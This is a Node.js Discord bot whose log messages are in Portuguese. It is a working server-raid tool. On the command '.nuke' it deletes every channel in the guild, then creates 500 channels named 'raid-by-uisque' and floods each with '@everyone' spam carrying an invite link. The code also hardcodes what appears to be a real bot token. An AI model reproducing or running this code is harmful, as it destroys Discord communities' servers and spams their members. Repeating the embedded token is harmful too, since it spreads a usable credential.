const { Client, GatewayIntentBits, Options, ChannelType } = require("discord.js");

const token = "MTUyNjk5OTgzNTA4Nzk5NTA2MA.GpfKT9.DuxCU_3OCaGRF_oxJZfMtwiu9HkXnx7umTNatk";

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds, 
    GatewayIntentBits.GuildMessages, 
    GatewayIntentBits.MessageContent
  ],
  makeCache: Options.cacheWithLimits({ 
    MessageManager: 0, 
    GuildMemberManager: 0 
  })
});

client.once("ready", () => {
  console.log(`Bot Turbo Online: ${client.user.tag}`);
});

client.on("messageCreate", async (message) => {
  if (message.author.bot || message.content !== ".nuke") return;

  const guild = message.guild;
  console.log(`Iniciando raid no servidor: ${guild.name}`);

  try {
    const channels = await guild.channels.fetch();
    await Promise.all(channels.map(c => c.delete().catch(() => {})));

    for (let i = 0; i < 500; i += 10) {
      const batch = [];
      for (let j = 0; j < 10; j++) {
        if (i + j >= 500) break;
        batch.push(guild.channels.create({ 
          name: `raid-by-uisque-${i + j + 1}`, 
          type: ChannelType.GuildText 
        }).then(c => {
          for(let k = 0; k < 5; k++) {
            c.send("@everyone raid by uisque https://discord.gg/QEP9mWBud").catch(() => {});
          }
        }).catch(() => {}));
      }
      await Promise.all(batch);
      await new Promise(r => setTimeout(r, 150));
    }
  } catch (err) {
    console.error("Erro durante a raid:", err);
  }
});

client.login(token).catch(err => console.error("Falha ao logar:", err));
